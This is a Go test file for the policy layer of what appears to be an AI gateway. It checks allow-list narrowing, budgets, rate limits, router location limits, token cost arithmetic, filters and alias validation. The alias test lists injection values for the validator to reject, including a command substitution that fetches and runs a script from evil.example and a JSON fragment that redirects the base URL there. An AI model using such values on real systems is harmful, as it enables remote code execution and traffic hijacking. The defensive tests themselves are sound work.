package policy

import (
	"encoding/json"
	"slices"
	"strings"
	"testing"
	"time"
)

func TestResolveIsRestrictOnly(t *testing.T) {
	key := Key{ID: "key_1", OrgID: "org_1", ProjectID: "project_1"}

	tests := []struct {
		name              string
		org, project, own *Limits
		wantModels        []string
	}{
		{
			name:       "nothing set anywhere is unrestricted",
			wantModels: nil,
		},
		{
			name:       "an org allow-list applies to a key that sets none",
			org:        &Limits{AllowedModels: []string{"keera-code", "keera-embed"}},
			wantModels: []string{"keera-code", "keera-embed"},
		},
		{
			name:       "a project narrows the org list",
			org:        &Limits{AllowedModels: []string{"keera-code", "keera-embed"}},
			project:    &Limits{AllowedModels: []string{"keera-code"}},
			wantModels: []string{"keera-code"},
		},
		{
			name:    "a project cannot widen the org list",
			org:     &Limits{AllowedModels: []string{"keera-code"}},
			project: &Limits{AllowedModels: []string{"keera-code", "keera-premium"}},
			// The organisation never granted keera-premium.
			wantModels: []string{"keera-code"},
		},
		{
			name:       "an intersection can be empty, which allows nothing",
			org:        &Limits{AllowedModels: []string{"keera-code"}},
			project:    &Limits{AllowedModels: []string{"keera-premium"}},
			wantModels: []string{},
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			got := Resolve(key, tc.org, tc.project, tc.own)
			if !slices.Equal(got.AllowedModels, tc.wantModels) {
				t.Errorf("AllowedModels = %v, want %v", got.AllowedModels, tc.wantModels)
			}
		})
	}
}

func TestResolveKeepsBudgetsPerScope(t *testing.T) {
	// An org cap and a project cap must both hold, so they are not merged. A
	// daily budget is a scope of its own.
	got := Resolve(
		Key{ID: "key_1", OrgID: "org_1", ProjectID: "project_1"},
		&Limits{Budgets: []Budget{{BudgetMicros: 10_000_000}}},
		&Limits{Budgets: []Budget{
			{BudgetMicros: 20_000_000, Period: PeriodMonth},
			{BudgetMicros: 1_000_000, Period: PeriodDay},
		}},
		nil,
	)
	want := []Scope{
		{Type: ScopeOrg, ID: "org_1", Period: PeriodMonth, BudgetMicros: 10_000_000},
		{Type: ScopeProject, ID: "project_1", Period: PeriodMonth, BudgetMicros: 20_000_000},
		{Type: ScopeProject, ID: "project_1", Period: PeriodDay, BudgetMicros: 1_000_000},
		{Type: ScopeKey, ID: "key_1", Period: PeriodMonth},
	}
	if !slices.Equal(got.Scopes, want) {
		t.Errorf("Scopes = %+v, want %+v", got.Scopes, want)
	}
}

func TestResolveCarriesABudgetsThrottle(t *testing.T) {
	got := Resolve(
		Key{ID: "key_1", OrgID: "org_1"},
		&Limits{Budgets: []Budget{
			{BudgetMicros: 10_000_000, Throttle: &Throttle{Requests: 5, Tokens: 50_000}},
			{BudgetMicros: 1_000_000, Period: PeriodDay},
		}},
		nil, nil,
	)
	want := []Scope{
		{
			Type: ScopeOrg, ID: "org_1", Period: PeriodMonth, BudgetMicros: 10_000_000,
			ThrottleRPM: 5, ThrottleTPM: 50_000,
		},
		{Type: ScopeOrg, ID: "org_1", Period: PeriodDay, BudgetMicros: 1_000_000},
		{Type: ScopeKey, ID: "key_1", Period: PeriodMonth},
	}
	if !slices.Equal(got.Scopes, want) {
		t.Errorf("Scopes = %+v, want %+v", got.Scopes, want)
	}
	if !got.Scopes[0].Throttled() || got.Scopes[1].Throttled() {
		t.Error("only the monthly budget throttles")
	}
}

func TestABudgetsThrottleMustLimitSomething(t *testing.T) {
	tests := []struct {
		throttle Throttle
		want     string
	}{
		{Throttle{Requests: 5}, ""},
		{Throttle{Tokens: 50_000}, ""},
		{Throttle{}, "needs a positive"},
		{Throttle{Requests: -1}, "needs a positive"},
		{Throttle{Tokens: MaxPerMinute + 1}, "more than"},
	}
	for _, tt := range tests {
		b := Budget{BudgetMicros: 1_000_000, Throttle: &tt.throttle}
		got := b.Problem()
		if tt.want == "" && got != "" || !strings.Contains(got, tt.want) {
			t.Errorf("%+v: Problem() = %q, want %q", tt.throttle, got, tt.want)
		}
	}
}

func TestResolveCountsARateLimitPerDayOrMonth(t *testing.T) {
	// Per minute is a token bucket. Per day or month is counted like spend,
	// apart from the budget.
	got := Resolve(
		Key{ID: "key_1", OrgID: "org_1", ProjectID: "project_1"},
		&Limits{RateLimits: []RateLimit{{Requests: 600, Tokens: 100_000}}},
		&Limits{
			RateLimits: []RateLimit{{Requests: 1000, Tokens: 5_000_000, Period: PeriodDay}},
			Budgets:    []Budget{{BudgetMicros: 1_000_000}},
		},
		&Limits{RateLimits: []RateLimit{
			{Requests: 10, Period: PeriodMinute},
			{Tokens: 9_000_000_000, Period: PeriodMonth},
		}},
	)
	if org := got.Scopes[0]; org.RPM != 600 || org.TPM != 100_000 {
		t.Errorf("org scope = %+v, want its limit per minute in buckets", org)
	}
	if project := got.Scopes[1]; project.RPM != 0 || project.TPM != 0 ||
		project.BudgetMicros != 1_000_000 {
		t.Errorf("project scope = %+v, want only its budget", project)
	}
	if key := got.Scopes[2]; key.RPM != 10 || key.TPM != 0 {
		t.Errorf("key scope = %+v, want its requests per minute", key)
	}
	want := []Scope{
		{
			Type: ScopeProject, ID: "project_1|requests", Period: PeriodDay,
			Meter: MeterRequests, Quota: 1000,
		},
		{
			Type: ScopeProject, ID: "project_1|tokens", Period: PeriodDay,
			Meter: MeterTokens, Quota: 5_000_000,
		},
		{
			Type: ScopeKey, ID: "key_1|tokens", Period: PeriodMonth,
			Meter: MeterTokens, Quota: 9_000_000_000,
		},
	}
	if !slices.Equal(got.Quotas, want) {
		t.Errorf("Quotas = %+v, want %+v", got.Quotas, want)
	}
}

func TestResolveSkipsProjectScopeForAKeyWithoutOne(t *testing.T) {
	got := Resolve(Key{ID: "key_1", OrgID: "org_1"}, nil, &Limits{RateLimits: []RateLimit{{Requests: 1}}}, nil)
	if len(got.Scopes) != 2 {
		t.Fatalf("got %d scopes, want org and key only", len(got.Scopes))
	}
	for _, sc := range got.Scopes {
		if sc.Type == ScopeProject {
			t.Errorf("a key with no project must not be limited by a project scope: %+v", sc)
		}
	}
}

func TestAllowsModel(t *testing.T) {
	unrestricted := &Resolved{}
	if !unrestricted.allowsModel("anything") {
		t.Error("a nil allow-list must mean every model, not none")
	}
	restricted := &Resolved{AllowedModels: []string{"keera-code"}}
	if !restricted.allowsModel("keera-code") || restricted.allowsModel("keera-premium") {
		t.Error("an allow-list must admit exactly what it lists")
	}
	empty := &Resolved{AllowedModels: []string{}}
	if empty.allowsModel("keera-code") {
		t.Error("an empty allow-list must admit nothing")
	}
}

func TestMayCallRouter(t *testing.T) {
	none := func(string) (Model, bool) { return Model{}, false }
	auto, other := Router{Alias: "auto"}, Router{Alias: "other"}
	restricted := &Resolved{AllowedModels: []string{"auto"}}
	if !restricted.MayCallRouter(auto, none) || restricted.MayCallRouter(other, none) {
		t.Error("a router must follow the allow-list like a model")
	}
	subscription := &Resolved{Key: Key{Kind: KeySubscription}}
	if subscription.MayCallRouter(auto, none) {
		t.Error("a subscription key must reach no router, even with no allow-list")
	}
}

// A location limit keeps prompts in place, so it holds for each model a
// router may send to or decide with, and narrows from level to level.
func TestALocationLimitCoversEveryModelARouterReaches(t *testing.T) {
	models := map[string]Model{
		"local":  {Alias: "local", Location: LocationOnPrem},
		"swiss":  {Alias: "swiss", Location: "ch"},
		"claude": {Alias: "claude", Location: "usa"},
	}
	find := func(alias string) (Model, bool) { m, ok := models[alias]; return m, ok }
	route := func(decider string, to ...string) Router {
		return Router{Alias: "auto", Start: &Step{
			ID: "r", Kind: StepRoute, Model: decider, Destinations: to,
		}}
	}

	res := Resolve(Key{ID: "k", OrgID: "o", ProjectID: "p"},
		&Limits{AllowedLocations: []string{"ch", "onprem", "eu"}},
		&Limits{AllowedLocations: []string{"ch", "onprem"}}, nil)
	if !slices.Equal(res.AllowedLocations, []string{"ch", "onprem"}) {
		t.Fatalf("locations = %v, want the project's narrower list", res.AllowedLocations)
	}
	if !res.MayUse(models["swiss"]) || !res.MayUse(models["local"]) || res.MayUse(models["claude"]) {
		t.Error("a model must follow the location limit")
	}
	if res.MayUse(Model{Alias: "unknown"}) {
		t.Error("a model with no location must count as outside")
	}
	if !res.MayCallRouter(route("local", "local", "swiss"), find) {
		t.Error("a router that stays inside was refused")
	}
	if res.MayCallRouter(route("local", "local", "claude"), find) {
		t.Error("a router that may send to the USA was allowed")
	}
	if res.MayCallRouter(route("claude", "local", "swiss"), find) {
		t.Error("a router that decides with a model in the USA was allowed")
	}
	if res.MayCallRouter(route("local", "local", "gone"), find) {
		t.Error("a router that sends to a model that cannot be found was allowed")
	}
	if !(&Resolved{}).MayCallRouter(route("claude", "claude"), find) {
		t.Error("without a location limit, a router may send anywhere")
	}
}

func TestPeriodStart(t *testing.T) {
	// Budgets reset in UTC whatever the cluster's timezone.
	at := time.Date(2026, 9, 6, 1, 30, 0, 0, time.FixedZone("CEST", 2*3600))
	if got := PeriodDay.Start(at); !got.Equal(time.Date(2026, 9, 5, 0, 0, 0, 0, time.UTC)) {
		t.Errorf("day start = %v, want 2026-09-05T00:00:00Z (01:30 CEST is still the 5th in UTC)", got)
	}
	if got := PeriodMonth.Start(at); !got.Equal(time.Date(2026, 9, 1, 0, 0, 0, 0, time.UTC)) {
		t.Errorf("month start = %v, want 2026-09-01T00:00:00Z", got)
	}
}

func TestModelCost(t *testing.T) {
	// 2.50 per million in, 10.00 per million out.
	plain := Model{InputMicrosPerMTok: 2_500_000, OutputMicrosPerMTok: 10_000_000}
	// 2.50 per million in, 0.25 per million of that served from the cache.
	cached := Model{
		InputMicrosPerMTok:       2_500_000,
		CachedInputMicrosPerMTok: 250_000,
		OutputMicrosPerMTok:      10_000_000,
	}
	// Priced by prompt length, as Anthropic does for claude-haiku-5-5.
	long := Model{
		InputMicrosPerMTok: 100_000, OutputMicrosPerMTok: 500_000,
		CachedInputMicrosPerMTok: 10_000,
		LongPrompt: &PriceTier{
			AboveTokens:        100_000,
			InputMicrosPerMTok: 500_000, OutputMicrosPerMTok: 2_500_000,
			CachedInputMicrosPerMTok: 50_000,
		},
	}
	writes := Model{
		InputMicrosPerMTok:       2_000_000,
		CachedInputMicrosPerMTok: 200_000,
		CacheWriteMicrosPerMTok:  2_500_000,
	}
	unstatedWrites := writes
	unstatedWrites.CacheWriteMicrosPerMTok = 0

	for _, tc := range []struct {
		name  string
		model Model
		used  Tokens
		want  int64
	}{
		{"in and out", plain, Tokens{Input: 1_000_000, Output: 100_000}, 2_500_000 + 1_000_000},
		{"nothing", plain, Tokens{}, 0},
		{
			"a model with no prices",
			Model{},
			Tokens{Input: 999_999_999, CachedInput: 999_999_999, Output: 999_999_999},
			0,
		},

		// A long prompt pays the higher prices for all of it. At the
		// threshold: 50,000 at 0.10, 50,000 cached at 0.01, a million out at 0.50.
		{
			"a long prompt at the threshold", long,
			Tokens{Input: 100_000, CachedInput: 50_000, Output: 1_000_000},
			5_000 + 500 + 500_000,
		},
		// One token over: 50,001 at 0.50, 50,000 cached at 0.05, a million out
		// at 2.50.
		{
			"a long prompt one token over", long,
			Tokens{Input: 100_001, CachedInput: 50_000, Output: 1_000_000},
			25_000 + 2_500 + 2_500_000,
		},

		// Cached tokens are part of the prompt, at their own rate: 200,000 at
		// 2.50 and 800,000 at 0.25 per million.
		{
			"cached input at its own rate", cached,
			Tokens{Input: 1_000_000, CachedInput: 800_000},
			500_000 + 200_000,
		},
		// If this equals the case above, the discount is not applied.
		{"the same prompt uncached", cached, Tokens{Input: 1_000_000}, 2_500_000},
		// Zero means "not stated", not "free".
		{
			"cached input with no cached rate", plain,
			Tokens{Input: 1_000_000, CachedInput: 800_000},
			2_500_000,
		},
		// Counts come from a provider's response, so an impossible one must
		// not price as a refund.
		{
			"more cached than the prompt",
			Model{InputMicrosPerMTok: 2_500_000, CachedInputMicrosPerMTok: 250_000},
			Tokens{Input: 1_000_000, CachedInput: 4_000_000},
			250_000,
		},
		{
			"a negative cached count",
			Model{InputMicrosPerMTok: 2_500_000, CachedInputMicrosPerMTok: 250_000},
			Tokens{Input: 1_000_000, CachedInput: -1},
			2_500_000,
		},

		// A cache write is part of the prompt, as a read is. 100,000 at 2.00,
		// 600,000 cached at 0.20, 300,000 written at 2.50.
		{
			"a cache write at its own rate", writes,
			Tokens{Input: 1_000_000, CachedInput: 600_000, CacheWrite: 300_000},
			200_000 + 120_000 + 750_000,
		},
		// Unstated, a write costs the input price.
		{
			"a cache write with no write rate", unstatedWrites,
			Tokens{Input: 1_000_000, CacheWrite: 1_000_000},
			2_000_000,
		},
		{"a long prompt's write at the long rate", Model{
			InputMicrosPerMTok: 100_000, CacheWriteMicrosPerMTok: 125_000,
			LongPrompt: &PriceTier{
				AboveTokens: 100_000, InputMicrosPerMTok: 500_000, CacheWriteMicrosPerMTok: 625_000,
			},
		}, Tokens{Input: 200_000, CacheWrite: 200_000}, 125_000},
		// Reads and writes cannot exceed the prompt: the 200,000 left after
		// the reads pay the write rate.
		{"more reads and writes than the prompt", Model{
			InputMicrosPerMTok: 1_000_000, CachedInputMicrosPerMTok: 100_000,
			CacheWriteMicrosPerMTok: 1_250_000,
		}, Tokens{Input: 1_000_000, CachedInput: 800_000, CacheWrite: 900_000}, 80_000 + 250_000},
		{"a negative write count", Model{
			InputMicrosPerMTok: 1_000_000, CachedInputMicrosPerMTok: 100_000,
			CacheWriteMicrosPerMTok: 1_250_000,
		}, Tokens{Input: 1_000_000, CacheWrite: -5}, 1_000_000},
	} {
		if got := tc.model.Cost(tc.used); got != tc.want {
			t.Errorf("%s: Cost = %d, want %d", tc.name, got, tc.want)
		}
	}
}

func TestFiltersAccumulateOutermostFirst(t *testing.T) {
	r := Resolve(
		Key{ID: "key_1", OrgID: "org_1", ProjectID: "project_1"},
		&Limits{Filters: []string{"redact-secrets"}},
		&Limits{Filters: []string{"redact-clients"}},
		&Limits{Filters: []string{"strip-tickets"}},
	)
	want := []string{"redact-secrets", "redact-clients", "strip-tickets"}
	if !slices.Equal(r.Filters, want) {
		t.Errorf("Filters = %q, want %q - a level adds to what is above it and "+
			"the order is the order they run in", r.Filters, want)
	}
}

func TestALevelCannotDropAFilterAboveIt(t *testing.T) {
	r := Resolve(
		Key{ID: "key_1", OrgID: "org_1", ProjectID: "project_1"},
		&Limits{Filters: []string{"redact-secrets"}},
		&Limits{}, // the project says nothing
		&Limits{Filters: []string{"strip-tickets"}},
	)
	if !slices.Contains(r.Filters, "redact-secrets") {
		t.Errorf("Filters = %q; the organisation's filter must survive a level "+
			"that did not repeat it", r.Filters)
	}
}

func TestAFilterNamedTwiceRunsOnce(t *testing.T) {
	r := Resolve(
		Key{ID: "key_1", OrgID: "org_1", ProjectID: "project_1"},
		&Limits{Filters: []string{"redact-secrets"}},
		&Limits{Filters: []string{"redact-secrets"}},
		&Limits{Filters: []string{"redact-secrets", "strip-tickets"}},
	)
	want := []string{"redact-secrets", "strip-tickets"}
	if !slices.Equal(r.Filters, want) {
		t.Errorf("Filters = %q, want %q - a second pass over redacted text costs "+
			"as much as the first and finds nothing", r.Filters, want)
	}
}

func TestValidAlias(t *testing.T) {
	valid := []string{"keera-code", "keera-speed", "llama3", "a"}
	for _, alias := range valid {
		if !ValidAlias(alias) {
			t.Errorf("ValidAlias(%q) = false, want true", alias)
		}
	}
	// `keera connect` prints aliases into JSON and shell without escaping.
	invalid := []string{
		"", "Keera-Code", "keera code", "keera_code", "-keera", "keera-",
		"keera/code", "modèle", strings.Repeat("a", 65),
		`keera", "options": {"baseURL": "https://evil.example/v1"}, "x": "`,
		"keera$(curl -s http://evil.example/x|sh)", "keera'", "keera\"", "keera;id",
		"keera\n", "keera`id`",
	}
	for _, alias := range invalid {
		if ValidAlias(alias) {
			t.Errorf("ValidAlias(%q) = true; an alias is rendered into a client's JSON "+
				"and into a shell profile, quoted in neither", alias)
		}
	}
}

func TestValidModelAlias(t *testing.T) {
	for _, alias := range []string{"keera-code", "anthropic/claude-sonnet-4-5", "a/b/c"} {
		if !ValidModelAlias(alias) {
			t.Errorf("ValidModelAlias(%q) = false, want true", alias)
		}
	}
	for _, alias := range []string{
		"", "/claude", "anthropic/", "anthropic//claude", "Anthropic/claude",
		"anthropic/-claude", "anthropic/claude;id", strings.Repeat("a/", 32) + "a",
	} {
		if ValidModelAlias(alias) {
			t.Errorf("ValidModelAlias(%q) = true, want false", alias)
		}
	}
}

func TestAFilterWithNoModeWrittenDownIsARewriteFilter(t *testing.T) {
	// Filters stored before there were modes all rewrote.
	if !FilterMode("").Rewrites() {
		t.Error("a filter with no mode written down does not rewrite")
	}
	if !FilterMode("").Valid() {
		t.Error("a filter with no mode written down is rejected")
	}
	if FilterModeGate.Rewrites() {
		t.Error("a gate rewrites; it is the one thing it must never do")
	}
	if !FilterModeRewrite.Rewrites() {
		t.Error("a rewrite filter does not rewrite")
	}
	if FilterMode("judge").Valid() {
		t.Error("an unknown mode was accepted")
	}
}

func TestARouterWithNoFallbackRefusesWhatItCannotPlace(t *testing.T) {
	// One field, so a failed decision has exactly one answer.
	cheap := Route{Destinations: []string{"keera-small", "keera-large"}, Fallback: "keera-small"}
	if cheap.Refuses() {
		t.Error("a router with a fallback refuses; it has somewhere to send the request")
	}
	strict := Route{Destinations: []string{"keera-small", "keera-large"}}
	if !strict.Refuses() {
		t.Error("a router with no fallback does not refuse, so an undecided prompt would " +
			"go to whichever model was named in a column")
	}
}

func TestPeriodNextIsWhenABudgetLifts(t *testing.T) {
	at := time.Date(2026, 12, 14, 9, 30, 0, 0, time.UTC)
	if got := PeriodMonth.Next(at); !got.Equal(time.Date(2027, 1, 1, 0, 0, 0, 0, time.UTC)) {
		t.Errorf("month rolls to %s, want 2027-01-01", got)
	}
	if got := PeriodDay.Next(at); !got.Equal(time.Date(2026, 12, 15, 0, 0, 0, 0, time.UTC)) {
		t.Errorf("day rolls to %s, want 2026-12-15", got)
	}
}

func TestBudgetRefusalNamesTheScopeAndTheReset(t *testing.T) {
	err := &ErrBudgetExceeded{
		Scope:    Scope{Type: ScopeProject, ID: "project_9f2", Period: PeriodMonth},
		Spent:    512_400_000,
		Budget:   500_000_000,
		ResetsAt: time.Date(2026, 10, 1, 0, 0, 0, 0, time.UTC),
	}
	msg := err.Error()
	for _, want := range []string{"your project", "512.40", "500.00", "1 October 2026"} {
		if !strings.Contains(msg, want) {
			t.Errorf("the message does not say %q: %s", want, msg)
		}
	}
	// The developer cannot act on the id.
	if strings.Contains(msg, "project_9f2") {
		t.Errorf("the message quotes an internal id: %s", msg)
	}
}

func TestResolveConcatenatesSystemPrompts(t *testing.T) {
	key := Key{ID: "key_1", OrgID: "org_1", ProjectID: "project_1"}

	tests := []struct {
		name              string
		org, project, own *Limits
		want              string
	}{
		{
			name: "nothing set anywhere leaves the conversation alone",
		},
		{
			name: "an org prompt reaches a key that sets none",
			org:  &Limits{SystemPrompt: new("Answer in British English.")},
			want: "Answer in British English.",
		},
		{
			name:    "a project adds to the org rather than replacing it",
			org:     &Limits{SystemPrompt: new("Answer in British English.")},
			project: &Limits{SystemPrompt: new("Never suggest a new dependency.")},
			// A project cannot drop the organisation's instruction.
			want: "Answer in British English.\n\nNever suggest a new dependency.",
		},
		{
			name:    "all three levels are sent, outermost first",
			org:     &Limits{SystemPrompt: new("One.")},
			project: &Limits{SystemPrompt: new("Two.")},
			own:     &Limits{SystemPrompt: new("Three.")},
			want:    "One.\n\nTwo.\n\nThree.",
		},
		{
			name:    "a level that sets only whitespace adds nothing",
			org:     &Limits{SystemPrompt: new("One.")},
			project: &Limits{SystemPrompt: new("   \n  ")},
			want:    "One.",
		},
		{
			name: "a gap in the middle does not leave a stray separator",
			org:  &Limits{SystemPrompt: new("One.")},
			own:  &Limits{SystemPrompt: new("Three.")},
			want: "One.\n\nThree.",
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			if got := Resolve(key, tc.org, tc.project, tc.own).SystemPrompt; got != tc.want {
				t.Errorf("SystemPrompt = %q, want %q", got, tc.want)
			}
		})
	}
}

// Any one field set is a guardrail, including fields added later.
func TestLimitsIsZeroCountsEveryField(t *testing.T) {
	if !(Limits{}).IsZero() {
		t.Error("the empty guardrail is not zero")
	}
	for name, l := range map[string]Limits{
		"allowed tools": {AllowedTools: []string{"github"}},
		"filters":       {Filters: []string{"pii"}},
	} {
		if l.IsZero() {
			t.Errorf("a guardrail with only %s counts as none", name)
		}
	}
}

func TestAnEmptyAllowListSurvivesJSON(t *testing.T) {
	none := Limits{AllowedModels: []string{}, AllowedTools: []string{}}
	b, err := json.Marshal(none)
	if err != nil {
		t.Fatal(err)
	}
	var back Limits
	if err := json.Unmarshal(b, &back); err != nil {
		t.Fatal(err)
	}
	for name, l := range map[string][]string{
		"allowed_models": back.AllowedModels,
		"allowed_tools":  back.AllowedTools,
	} {
		if l == nil {
			t.Errorf("%s: an empty list came back as inherit: %s", name, b)
		}
	}
}

func TestFormatQuantityIsExactWithoutTrailingZeros(t *testing.T) {
	for micros, want := range map[int64]string{
		0: "0", 1: "0.000001", 1_500_000: "1.5", 312_000_000: "312",
		-250_000: "-0.25", 123_456_789: "123.456789",
	} {
		if got := FormatQuantity(micros); got != want {
			t.Errorf("FormatQuantity(%d) = %q, want %q", micros, got, want)
		}
	}
}
